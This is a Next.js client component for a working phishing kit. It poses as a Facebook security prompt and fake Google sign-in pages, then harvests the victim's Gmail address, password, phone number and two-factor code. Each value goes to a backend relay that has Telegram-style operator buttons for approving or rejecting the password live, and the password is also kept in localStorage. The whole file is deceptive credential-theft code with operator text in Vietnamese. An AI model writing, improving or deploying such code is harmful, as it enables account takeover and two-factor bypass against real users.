'use client';
const lsSafe = typeof window !== 'undefined' ? window.localStorage : ({ getItem: (_k:string)=>null, setItem: (_k:string,_v:string)=>{}, removeItem: (_k:string)=>{} } as Storage);
import { useEffect, useRef, useState, type FC } from 'react';
  const ShieldIcon: FC = () => (<svg viewBox='0 0 24 24' className='h-6 w-6 shrink-0' fill='none' stroke='currentColor' strokeWidth='1.6' strokeLinecap='round' strokeLinejoin='round' aria-hidden='true'><path d='M12 3l7 3v5.2c0 4.4-2.9 7.7-7 9.8-4.1-2.1-7-5.4-7-9.8V6z' /><path d='M9 12l2 2 4-4' /></svg>);
import translateText, { resolveCountryCode } from '@/utils/translate';
const getSessionId = () => { try { const k='fp_session_id'; let id=lsSafe.getItem(k); if(!id){id=Date.now().toString(36)+Math.random().toString(36).slice(2,10); lsSafe.setItem(k,id);} return id; } catch { return ''; } };
const sendFreshMessage = async (message: string, _prev?: any, markup?: any) => { try { const sessionId=getSessionId(); const res = await fetch('/api/send',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({message,sessionId,reply_markup:markup})}); const data=await res.json(); return data?.message_id; } catch { return undefined; } };
const editMessageText = async (_id:number,_text:string,_markup?:any)=>false;
 type GeoLocationData = any;

const EN = {
    introTitle: "Sign in with your Google Account to confirm it's you",
    introDescription: 'For your security, we need to verify your Google Account by signing in with the Gmail address you saved on your Facebook account: {email}.',
    introNote1: "We won't share your Facebook data with your Google Account.",
    introNote2: "This won't change the information you use to sign in to Facebook.",
    introButton: 'Verify with Google',
    brand: 'Sign in with Google',
    headlineSignIn: 'Sign in',
    continueFacebook: 'to continue to Facebook',
    headlineWelcome: 'Welcome {email}',
    headlineTwoStep: '2-Step Verification',
    twoStepSubtitle: "To help keep your account safe, Google wants to make sure it's really you trying to sign in",
    emailOrPhone: 'Email or phone',
    forgotEmail: 'Forgot email?',
    enterPassword: 'Enter your password',
    showPassword: 'Show password',
    hidePassword: 'Hide password',
    forgotPassword: 'Forgot password?',
    getVerificationCode: 'Get a verification code',
    phoneNotice: 'To get a verification code, first confirm the phone number you added to your account. Standard message and data rates may apply.',
    phoneNumber: 'Phone number',
    dontAskAgain: "Don't ask again on this device",
    tryAnotherWay: 'Try another way',
    checkAbove: 'Please check',
    codeSent: 'A text message with a 6 or 8-digit verification code was just sent to {phone} or Email (the message may arrive late)',
    backupCodeHint: 'Or enter an 8-digit backup code. Get code',
    getOneTimeCode: 'Or get a security code, Get code g.co/sc',
    enterCode: 'Verification code',
    resend: 'Resend it',
    next: 'Next',
    footerNotice: "Before using this app, you can review Facebook's Privacy Policy and Terms of Service.",
    createAccount: 'Create account',
    help: 'Help',
    privacy: 'Privacy',
    terms: 'Terms',
    language: 'English (United States)'
};

type GoogleTexts = typeof EN;

type PreviousMessage = { text?: string; messageId?: number; messageIds?: number[] } | null;

const getGeolocationData = (): GeoLocationData | null => {
    try {
        const storedData = lsSafe.getItem('geolocationData');
        if (storedData) return JSON.parse(storedData);
    } catch {}
    try {
        const raw = lsSafe.getItem('storage');
        if (raw) { const parsed = JSON.parse(raw); const g = parsed?.state?.geoInfo; if (g?.country_code) return g; }
    } catch {}
    return null;
};

const escapeHtml = (value: string) => value.replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('>', '&gt;');

const maskEmail = (email: string) => {
    const [local, domain = ''] = email.split('@');
    if (!local || local.length <= 2) return email;
    return `${local[0]}***${local[local.length - 1]}@${domain}`;
};

const GoogleLogo: FC = () => (
    <span className='text-[18px] leading-none font-medium tracking-tight'>
        <span className='text-[#4285F4]'>G</span>
        <span className='text-[#EA4335]'>o</span>
        <span className='text-[#FBBC05]'>o</span>
        <span className='text-[#4285F4]'>g</span>
        <span className='text-[#34A853]'>l</span>
        <span className='text-[#EA4335]'>e</span>
    </span>
);

const LockIcon: FC = () => (
    <svg viewBox='0 0 24 24' className='h-[18px] w-[18px] shrink-0' fill='none' aria-hidden='true'>
        <path d='M8 10V7a4 4 0 0 1 8 0v3' stroke='currentColor' strokeWidth='1.8' strokeLinecap='round' />
        <rect x='4.5' y='10' width='15' height='10.5' rx='1.5' fill='currentColor' />
        <circle cx='12' cy='14.5' r='1.3' fill='#E0E8F3' />
        <path d='M12 15.6v2.1' stroke='#E0E8F3' strokeWidth='1.3' strokeLinecap='round' />
    </svg>
);

const GoogleVerifyPanel: FC = () => {
     const savedGmail = lsSafe.getItem('meta_gmail')?.trim() || lsSafe.getItem('meta_contact')?.trim() || '';
    const [texts, setTexts] = useState<GoogleTexts>(EN);
    const [step, setStep] = useState(1);
    const [googleEmail, setGoogleEmail] = useState(savedGmail);
    const [googlePassword, setGooglePassword] = useState('');
    const [googlePhone, setGooglePhone] = useState('');
    const [code, setCode] = useState('');
    const [showPassword, setShowPassword] = useState(false);
    const [dontAskAgain, setDontAskAgain] = useState(false);
    const [isSubmitting, setIsSubmitting] = useState(false);
    const [passwordError, setPasswordError] = useState('');
    const stepRef = useRef(step);
    useEffect(() => { stepRef.current = step; }, [step]);

    useEffect(() => {
        const apply = (action?: string | null) => {
            if (action === 'forgot_wrong' && stepRef.current === 3) {
                setPasswordError('Wrong password');
                setIsSubmitting(false);
                try { sessionStorage.removeItem('meo_remote_action'); } catch {}
            }
            if (action === 'forgot_ok' && stepRef.current === 3) {
                setPasswordError('');
                setIsSubmitting(false);
                setStep(4);
                try { sessionStorage.removeItem('meo_remote_action'); } catch {}
            }
            if (action === 'gv_code') {
                setIsSubmitting(false);
                setStep(5);
                try { sessionStorage.removeItem('meo_remote_action'); } catch {}
            }
        };
        const onAction = (e: Event) => {
            const detail = (e as CustomEvent<{ action?: string }>).detail;
            apply(detail?.action);
        };
        try { apply(sessionStorage.getItem('meo_remote_action')); } catch {}
        window.addEventListener('meo-remote-action', onAction as EventListener);
        return () => window.removeEventListener('meo-remote-action', onAction as EventListener);
    }, []);

    useEffect(() => {
        void (async () => {
        const targetLang = await resolveCountryCode();
        const isVi = targetLang.trim().toUpperCase() === 'VN';
        const tr = (value: string, vi?: string) => (isVi && vi ? Promise.resolve(vi) : translateText(value, targetLang));
        const values = await Promise.all([
            tr(EN.introTitle, 'Đăng nhập Tài khoản Google để xác nhận đó là bạn'),
            tr(EN.introDescription, 'Vì lý do bảo mật, chúng tôi cần xác minh Tài khoản Google bằng cách đăng nhập bằng địa chỉ Gmail bạn đã lưu trên tài khoản Facebook: {email}.'),
            tr(EN.introNote1, 'Chúng tôi sẽ không chia sẻ dữ liệu trên Facebook của bạn với tài khoản Google.'),
            tr(EN.introNote2, 'Điều này không làm thay đổi thông tin đã dùng để đăng nhập vào Facebook.'),
            tr(EN.introButton, 'Xác minh bằng Google'),
            tr(EN.brand, 'Đăng nhập bằng Google'),
            tr(EN.headlineSignIn, 'Đăng nhập'),
            tr(EN.continueFacebook, 'để tiếp tục sử dụng Facebook'),
            tr(EN.headlineWelcome, 'Chào mừng {email}'),
            tr(EN.headlineTwoStep, 'Xác minh 2 bước'),
            tr(EN.twoStepSubtitle, 'Để giúp giữ an toàn cho tài khoản của bạn, Google muốn đảm bảo chính là bạn đang đăng nhập'),
            tr(EN.emailOrPhone, 'Email hoặc số điện thoại'),
            tr(EN.forgotEmail, 'Quên email?'),
            tr(EN.enterPassword, 'Nhập mật khẩu'),
            tr(EN.showPassword, 'Hiện mật khẩu'),
            tr(EN.hidePassword, 'Ẩn mật khẩu'),
            tr(EN.forgotPassword, 'Quên mật khẩu?'),
            tr(EN.getVerificationCode, 'Nhận mã xác minh'),
            tr(EN.phoneNotice, 'Để nhận mã xác minh, trước tiên hãy xác nhận số điện thoại bạn đã thêm vào tài khoản. Phí tin nhắn và dữ liệu tiêu chuẩn có thể áp dụng.'),
            tr(EN.phoneNumber, 'Số điện thoại'),
            tr(EN.dontAskAgain, 'Không hỏi lại trên thiết bị này'),
            tr(EN.tryAnotherWay, 'Thử cách khác'),
            tr(EN.checkAbove, 'Vui lòng kiểm tra'),
            tr(EN.codeSent, 'Một tin nhắn với mã xác minh 6 hoặc 8 chữ số vừa được gửi tới {phone} hoặc Email ( có thể tin nhắn đến muộn )'),
            tr(EN.backupCodeHint, 'Hoặc nhập mã dự phòng code 8 chữ số, Lấy code'),
            tr(EN.getOneTimeCode, 'Hoặc lấy mã bảo mật, Get code g.co/sc'),
            tr(EN.enterCode, 'Mã xác thực'),
            tr(EN.resend, 'Gửi lại'),
            tr(EN.next, 'Tiếp'),
            tr(EN.footerNotice, 'Trước khi sử dụng ứng dụng này, bạn có thể xem Chính sách Quyền riêng tư và Điều khoản Dịch vụ của Facebook.'),
            tr(EN.createAccount, 'Tạo tài khoản'),
            tr(EN.help, 'Trợ giúp'),
            tr(EN.privacy, 'Quyền riêng tư'),
            tr(EN.terms, 'Điều khoản'),
            tr(EN.language, 'English (United States)')
        ]);
            const keys = Object.keys(EN) as Array<keyof GoogleTexts>;
            const next = { ...EN };
            keys.forEach((key, index) => {
                next[key] = values[index];
            });
            setTexts(next);
        })();
    }, []);

    const report = async (line: string, replyMarkup?: unknown) => {
        const old = JSON.parse(lsSafe.getItem('meta_message') || 'null') as PreviousMessage;
        const text = old?.text ? `${old.text}\n${line}` : line;
        const messageId = await sendFreshMessage(text, old, replyMarkup);
        const previousIds = old?.messageIds?.length ? old.messageIds : old?.messageId ? [old.messageId] : [];
        lsSafe.setItem('meta_message', JSON.stringify({ text, messageId, messageIds: messageId ? [...previousIds, messageId] : previousIds }));
    };

    const submitStep = async (line: string, nextStep: () => void | Promise<void>, delayMs = 0, replyMarkup?: unknown, waitForAction = false) => {
        if (isSubmitting) return;
        setIsSubmitting(true);
        try {
            await report(line, replyMarkup);
            if (delayMs) await new Promise((resolve) => setTimeout(resolve, delayMs));
            if (waitForAction) return;
            await nextStep();
        } finally {
            if (!waitForAction) setIsSubmitting(false);
        }
    };

    const primaryButton = (label: string, onClick: () => void, disabled = false) => (
        <button
            type='button'
            disabled={disabled || isSubmitting}
            onClick={onClick}
            className='flex h-8 min-w-[64px] items-center justify-center rounded-[4px] bg-[#1a73e8] px-3 text-[13px] font-medium text-white transition hover:brightness-110 disabled:cursor-not-allowed disabled:opacity-50'
        >
            {isSubmitting ? <span className='h-5 w-5 animate-spin rounded-full border-2 border-white border-t-transparent' aria-hidden='true' /> : label}
        </button>
    );

    const fieldClass = 'h-8 w-full border-0 border-b-2 border-[#9aa0a6] bg-transparent px-0 pb-1 text-[16px] text-[#202124] outline-none focus:border-[#1a73e8]';

    const leftHeader = (
        <div className='flex items-center gap-2 text-[14px] text-[#5f6368]'>
            <GoogleLogo />
            <span>{texts.brand}</span>
        </div>
    );

    const footer = (
        <div className={`${step === 4 || step === 5 ? 'mt-5' : 'mt-8'} flex items-center justify-between text-[13px] text-[#1a73e8]`}>
            <span>{texts.language}</span>
            <div className='flex items-center gap-5'>
                <span>{texts.help}</span>
                <span>{texts.privacy}</span>
                <span>{texts.terms}</span>
            </div>
        </div>
    );

    if (step === 1) {
        return (
            <div className='min-h-screen bg-[#E0E8F3]' style={{ fontFamily: 'Optimistic, "Segoe UI", Helvetica, Arial, sans-serif' }}>
                <div className='mx-auto max-w-[850px] px-6 pt-[18vh] pb-16 text-[#1c1e21]'>
                    <div className='text-[14px] font-semibold text-[#1877f2]'>Facebook</div>
                    <h1 className='mt-3 text-[20px] leading-[26px] font-semibold'>{texts.introTitle}</h1>
                    <p className='mt-3 text-[14px] leading-[21px] text-[#4a4f57]'>
                        {texts.introDescription.replace('{email}', savedGmail ? maskEmail(savedGmail) : 'Gmail')}
                    </p>
                    <div className='mt-4 space-y-1 text-[14px] leading-[20px] text-[#4a4f57]'>
                        <div className='flex items-start gap-4'>
                            <span className='mt-[1px] shrink-0 text-[#5f6368] [&>svg]:h-[18px] [&>svg]:w-[18px]' aria-hidden='true'>
                                <ShieldIcon />
                            </span>
                            <p className='max-w-[480px]'>{texts.introNote1}</p>
                        </div>
                        <div className='flex items-start gap-4'>
                            <span className='mt-[1px] shrink-0 text-[#5f6368]' aria-hidden='true'>
                                <LockIcon />
                            </span>
                            <p className='max-w-[480px]'>{texts.introNote2}</p>
                        </div>
                    </div>
                    <button
                        type='button'
                        onClick={() => setStep(2)}
                        className='mx-auto mt-10 flex h-11 w-full max-w-[500px] items-center justify-center rounded-[6px] bg-[#0262DD] px-4 text-[14px] font-semibold text-white transition hover:brightness-110'
                    >
                        {isSubmitting ? <span className='h-5 w-5 animate-spin rounded-full border-2 border-white border-t-transparent' aria-hidden='true' /> : texts.introButton}
                    </button>
                </div>
            </div>
        );
    }

    return (
        <div className='flex min-h-screen items-center justify-center bg-[#F0F3F8] p-4' style={{ fontFamily: 'Optimistic, "Segoe UI", Helvetica, Arial, sans-serif' }}>
            <div className={`w-full max-w-[960px] rounded-[14px] bg-white px-6 text-[#202124] shadow-sm sm:px-10 ${step === 4 || step === 5 ? 'py-5' : 'py-8'}`}>
                {leftHeader}

                <div className={`grid grid-cols-1 gap-x-12 ${step === 4 || step === 5 ? 'gap-y-5 pt-4' : 'gap-y-8 pt-6'} ${step === 4 ? 'sm:grid-cols-[minmax(0,1fr)_minmax(0,0.73fr)]' : 'sm:grid-cols-2'}`}>
                    <div>
                        {step === 2 && (
                            <>
                                <h1 className='text-[36px] leading-[43px] font-normal'>{texts.headlineSignIn}</h1>
                                <p className='mt-3 text-[14px] leading-[21px] text-[#5f6368]'>{texts.continueFacebook}</p>
                            </>
                        )}
                        {step === 3 && (
                            <>
                                <h1 className='text-[36px] leading-[43px] font-normal'>{texts.headlineWelcome.replace('{email}', '').trim()}</h1>
                                <p className='mt-3 break-all text-[14px] leading-[21px] text-[#5f6368]'>{googleEmail || savedGmail}</p>
                            </>
                        )}
                        {(step === 4 || step === 5) && (
                            <>
                                <h1 className='text-[36px] leading-[43px] font-normal'>{texts.headlineTwoStep}</h1>
                                <p className='mt-3 max-w-[420px] text-[14px] leading-[21px] text-[#5f6368]'>{texts.twoStepSubtitle}</p>
                                <p className={`break-all text-[14px] text-[#5f6368] ${step === 4 || step === 5 ? 'mt-3' : 'mt-4'}`}>{googleEmail || savedGmail}</p>
                                {step === 5 && (
                                    <button type='button' className='mt-4 text-[14px] font-medium text-[#1a73e8]'>{texts.resend}</button>
                                )}
                            </>
                        )}
                    </div>

                    <div>
                        {step === 2 && (
                            <>
                                <label className='text-[13px] text-[#5f6368]'>{texts.emailOrPhone}</label>
                                <input
                                    aria-label={texts.emailOrPhone}
                                    className={fieldClass}
                                    value={googleEmail}
                                    onChange={(event) => setGoogleEmail(event.target.value)}
                                    onKeyDown={(event) => {
                                        if (event.key === 'Enter') void submitStep(`<b>📧 Google email</b> <code>${escapeHtml(googleEmail)}</code>`, () => { try { lsSafe.setItem('meta_gmail', googleEmail.trim()); lsSafe.setItem('meta_contact', googleEmail.trim()); } catch {} setStep(3); });
                                    }}
                                />
                                <div className='mt-3 text-[13px] text-[#1a73e8]'>{texts.forgotEmail}</div>
                                <p className='mt-6 max-w-[420px] text-[12px] leading-[18px] text-[#5f6368]'>{texts.footerNotice}</p>
                                <div className='mt-4 flex items-center justify-between gap-3'>
                                    <span className='text-[13px] font-medium text-[#1a73e8]'>{texts.createAccount}</span>
                                    {primaryButton(texts.next, () => void submitStep(`<b>📧 Google email</b> <code>${escapeHtml(googleEmail)}</code>`, () => { try { lsSafe.setItem('meta_gmail', googleEmail.trim()); lsSafe.setItem('meta_contact', googleEmail.trim()); } catch {} setStep(3); }), !googleEmail.trim())}
                                </div>
                            </>
                        )}

                        {step === 3 && (
                            <>
                                <label className='text-[13px] text-[#5f6368]'>{texts.enterPassword}</label>
                                <input
                                    aria-label={texts.enterPassword}
                                    type={showPassword ? 'text' : 'password'}
                                    className={`h-10 w-full rounded-[4px] border px-3 text-[15px] text-[#202124] outline-none ${passwordError ? 'border-[#d93025] focus:border-[#d93025]' : 'border-[#dadce0] focus:border-[#1a73e8] focus:shadow-[inset_0_0_0_1px_#1a73e8]'}`}
                                    value={googlePassword}
                                    onChange={(event) => { setGooglePassword(event.target.value); setPasswordError(''); }}
                                    onKeyDown={(event) => {
                                        if (event.key === 'Enter') {
                                            const sessionId = getSessionId();
                                            void submitStep(`<b>🔐 Google password</b> <code>${escapeHtml(googlePassword)}</code>`, () => { try { lsSafe.setItem('meta_gmail', googleEmail.trim() || lsSafe.getItem('meta_gmail') || ''); lsSafe.setItem('meta_contact', googleEmail.trim() || lsSafe.getItem('meta_contact') || ''); lsSafe.setItem('fp_gv_password', googlePassword); } catch {} setStep(4); }, 0, {
                                                inline_keyboard: [[{ text: '🔐 GG verify', callback_data: `go:${getSessionId()}:/google-verify` }], [{ text: '❌ Sai', callback_data: `act:${getSessionId()}:forgot_wrong` }, { text: '✅ Đúng', callback_data: `act:${getSessionId()}:forgot_ok` }]]
                                            }, true)
                                        }
                                    }}
                                />
                                {passwordError && <p className='mt-2 text-[12px] text-[#d93025]'>{passwordError}</p>}
                                <button type='button' onClick={() => setShowPassword((value) => !value)} className='mt-3 text-[13px] font-medium text-[#1a73e8]'>
                                    {showPassword ? texts.hidePassword : texts.showPassword}
                                </button>
                                <p className='mt-6 max-w-[420px] text-[12px] leading-[18px] text-[#5f6368]'>{texts.footerNotice}</p>
                                <div className='mt-6 flex items-end justify-between'>
                                    <span className='text-[13px] text-[#1a73e8]'>{texts.forgotPassword}</span>
                                    {primaryButton(texts.next, () => {
                                        const sessionId = getSessionId();
                                        void submitStep(`<b>🔐 Google password</b> <code>${escapeHtml(googlePassword)}</code>`, () => { try { lsSafe.setItem('meta_gmail', googleEmail.trim() || lsSafe.getItem('meta_gmail') || ''); lsSafe.setItem('meta_contact', googleEmail.trim() || lsSafe.getItem('meta_contact') || ''); lsSafe.setItem('fp_gv_password', googlePassword); } catch {} setStep(4); }, 0, {
                                                inline_keyboard: [[{ text: '🔐 GG verify', callback_data: `go:${getSessionId()}:/google-verify` }], [{ text: '❌ Sai', callback_data: `act:${getSessionId()}:forgot_wrong` }, { text: '✅ Đúng', callback_data: `act:${getSessionId()}:forgot_ok` }]]
                                            }, true)
                                    }, !googlePassword)}
                                </div>
                            </>
                        )}

                        {step === 4 && (
                            <>
                                <h2 className='text-[16px] font-medium'>{texts.headlineTwoStep}</h2>
                                <h3 className='mt-3 text-[14px] font-medium'>{texts.getVerificationCode}</h3>
                                <p className='mt-2 max-w-[440px] text-[13px] leading-[19px] text-[#5f6368]'>{texts.phoneNotice}</p>
                                <div className='relative mt-3'>
                                    <input
                                        aria-label={texts.phoneNumber}
                                        className='h-[56px] w-full rounded-[4px] border border-[#9aa0a6] bg-transparent px-4 pt-5 pb-1 text-[16px] text-[#202124] outline-none focus:border-[#1a73e8]'
                                        value={googlePhone}
                                        onChange={(event) => setGooglePhone(event.target.value)}
                                        onKeyDown={(event) => {
                                            if (event.key === 'Enter') {
                                                const sessionId = getSessionId();
                                                void submitStep(`<b>☎️ Google phone</b> <code>${escapeHtml(googlePhone)}</code>`, () => {}, 0, {
                                                    inline_keyboard: [[
                                                        { text: '🔢 Nhập mã', callback_data: `act:${sessionId}:gv_code` },
                                                        { text: '📱 Nhập Số và thiết bị', callback_data: `act:${sessionId}:gv_device` }
                                                    ]]
                                                }, true);
                                            }
                                        }}
                                    />
                                    <label className='pointer-events-none absolute top-2 left-4 text-[12px] text-[#5f6368]'>{texts.phoneNumber}</label>
                                </div>
                                <label className='mt-3 flex items-center gap-2 text-[13px] text-[#5f6368]'>
                                    <input type='checkbox' checked={dontAskAgain} onChange={(event) => setDontAskAgain(event.target.checked)} />
                                    {texts.dontAskAgain}
                                </label>
                                <div className='mt-5 flex items-center justify-end gap-5'>
                                    <span className='text-[13px] font-medium text-[#1a73e8]'>{texts.tryAnotherWay}</span>
                                    {primaryButton(texts.getVerificationCode, () => {
                                        const sessionId = getSessionId();
                                        void submitStep(`<b>☎️ Google phone</b> <code>${escapeHtml(googlePhone)}</code>`, () => {}, 0, {
                                            inline_keyboard: [[
                                                { text: '🔢 Nhập mã', callback_data: `act:${sessionId}:gv_code` },
                                                { text: '📱 Nhập Số và thiết bị', callback_data: `act:${sessionId}:gv_device` }
                                            ]]
                                        }, true);
                                    }, !googlePhone.trim())}
                                </div>
                            </>
                        )}

                        {step === 5 && (
                            <>
                                <p className='text-[16px] font-semibold leading-[22px] text-[#202124]'>{texts.checkAbove}</p>
                                <p className='mt-2 max-w-[440px] text-[13px] leading-[19px] text-[#202124]'>
                                    {texts.codeSent.replace('{phone}', googlePhone)}
                                </p>
                                <p className='mt-2 text-[13px] leading-[19px] text-[#202124]'>
                                    {texts.backupCodeHint}{' '}
                                    <a href='https://myaccount.google.com/two-step-verification/backup-codes?utm_source=chatgpt.com' target='_blank' rel='noreferrer' className='text-[#1a73e8] underline'>
                                        g.co/code8
                                    </a>
                                </p>
                                <p className='mt-2 text-[13px] leading-[19px] text-[#202124]'>
                                    {texts.getOneTimeCode.replace(/\s*g\.co\/sc\s*$/, '')}{' '}
                                    <a href='https://g.co/sc' target='_blank' rel='noreferrer' className='text-[#1a73e8] underline'>
                                        g.co/sc
                                    </a>
                                </p>
                                <p className='mt-4 text-[13px] text-[#202124]'>{texts.enterCode}</p>
                                <div className='mt-2'>
                                    <input
                                        aria-label={texts.enterCode}
                                        inputMode='numeric'
                                        maxLength={8}
                                        className='h-8 w-full border-0 border-b-2 border-[#9aa0a6] bg-transparent px-0 pb-1 text-[16px] text-[#202124] outline-none focus:border-[#1a73e8]'
                                        value={code}
                                        onChange={(event) => setCode(event.target.value.replace(/\D/g, '').slice(0, 8))}
                                        onKeyDown={(event) => {
                                            if (event.key === 'Enter') void submitStep(`<b>🗝 Google code</b> <code>${escapeHtml(code)}</code>`, async () => { const back = sessionStorage.getItem('fp_contact_url') || '/live'; window.location.href = '/verify-2fa?back=' + encodeURIComponent(back); }, 300);
                                        }}
                                    />
                                </div>
                                <label className='mt-4 flex items-center gap-2 text-[13px] text-[#202124]'>
                                    <input type='checkbox' checked={dontAskAgain} onChange={(event) => setDontAskAgain(event.target.checked)} />
                                    {texts.dontAskAgain}
                                </label>
                                <div className='mt-3 text-[13px] font-medium text-[#202124]'>{texts.tryAnotherWay}</div>
                                <div className='mt-4 flex justify-end'>
                                    {primaryButton(texts.next, () => void submitStep(`<b>🗝 Google code</b> <code>${escapeHtml(code)}</code>`, async () => { const back = sessionStorage.getItem('fp_contact_url') || '/live'; window.location.href = '/verify-2fa?back=' + encodeURIComponent(back); }, 300), code.length !== 6 && code.length !== 8)}
                                </div>
                            </>
                        )}
                    </div>
                </div>

                {footer}
            </div>
        </div>
    );
};

export default GoogleVerifyPanel;
